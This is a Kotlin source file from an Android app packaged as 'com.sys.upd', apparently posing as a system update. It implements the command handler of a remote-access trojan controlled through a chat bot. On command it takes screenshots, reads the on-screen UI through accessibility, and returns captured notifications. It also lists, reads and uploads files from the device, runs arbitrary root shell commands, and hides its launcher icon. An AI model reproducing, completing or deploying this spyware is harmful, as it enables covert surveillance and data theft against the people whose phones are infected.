package com.sys.upd
import android.content.ComponentName
import android.content.Context
import android.content.pm.PackageManager
import android.os.Build
import java.io.File

object Cmd {
    fun run(c: Context, t: String) {
        val p = t.removePrefix("/").split(" ", limit = 2)
        val a = p.getOrElse(1) { "" }
        Thread {
            when (p[0].lowercase()) {
                "start" -> Bot.text(c, "aktif")
                "ss" -> Shot.grab(c)?.let { Bot.photo(c, it, "screenshot") } ?: Bot.text(c, "gagal ss")
                "ui" -> Bot.text(c, Acc.inst?.ui() ?: "aksesibilitas mati")
                "notif" -> Bot.text(c, File(c.filesDir, "n.log").let {
                    if (it.exists()) it.readText().takeLast(3800) else "(kosong)" })
                "clr" -> { File(c.filesDir, "n.log").writeText(""); Bot.text(c, "log dibersihkan") }
                "ls" -> Bot.text(c, File(a.ifEmpty { "/sdcard" }).let {
                    it.list()?.joinToString("\n") ?: "gagal" })
                "cat" -> runCatching { Bot.text(c, File(a).readText().take(3800)) }
                    .onFailure { Bot.text(c, "gagal baca") }
                "get" -> runCatching {
                    val f = File(a)
                    if (f.length() < 9_000_000) Bot.doc(c, f.name, f.readBytes(), a) else Bot.text(c, "kebesaran")
                }.onFailure { Bot.text(c, "gagal ambil") }
                "sh" -> runCatching {
                    val pr = ProcessBuilder("su", "-c", a).redirectErrorStream(true).start()
                    Bot.text(c, pr.inputStream.bufferedReader().readText().take(3500))
                }.onFailure { Bot.text(c, "butuh root") }
                "info" -> Bot.text(c, "${Build.MANUFACTURER} ${Build.MODEL}\nAndroid ${Build.VERSION.RELEASE}\n" +
                    "root=${runCatching { ProcessBuilder("su","-c","id").start().waitFor() }.getOrDefault(-1) == 0}\n" +
                    "acc=${Acc.inst != null}\nbaterai=${B(c)}%")
                "icon_on" -> icon(c, true)
                "icon_off" -> icon(c, false)
                else -> Bot.text(c, "perintah: /ss /ui /notif /clr /ls /cat /get /sh /info /icon_on /icon_off")
            }
        }.start()
    }
    private fun B(c: Context): Int = (c.getSystemService(Context.BATTERY_SERVICE) as android.os.BatteryManager)
        .getIntProperty(android.os.BatteryManager.BATTERY_PROPERTY_CAPACITY)
    private fun icon(c: Context, on: Boolean) = c.packageManager.setComponentEnabledSetting(
        ComponentName(c, "com.sys.upd.L"),
        if (on) PackageManager.COMPONENT_ENABLED_STATE_ENABLED else PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
        PackageManager.DONT_KILL_APP)
}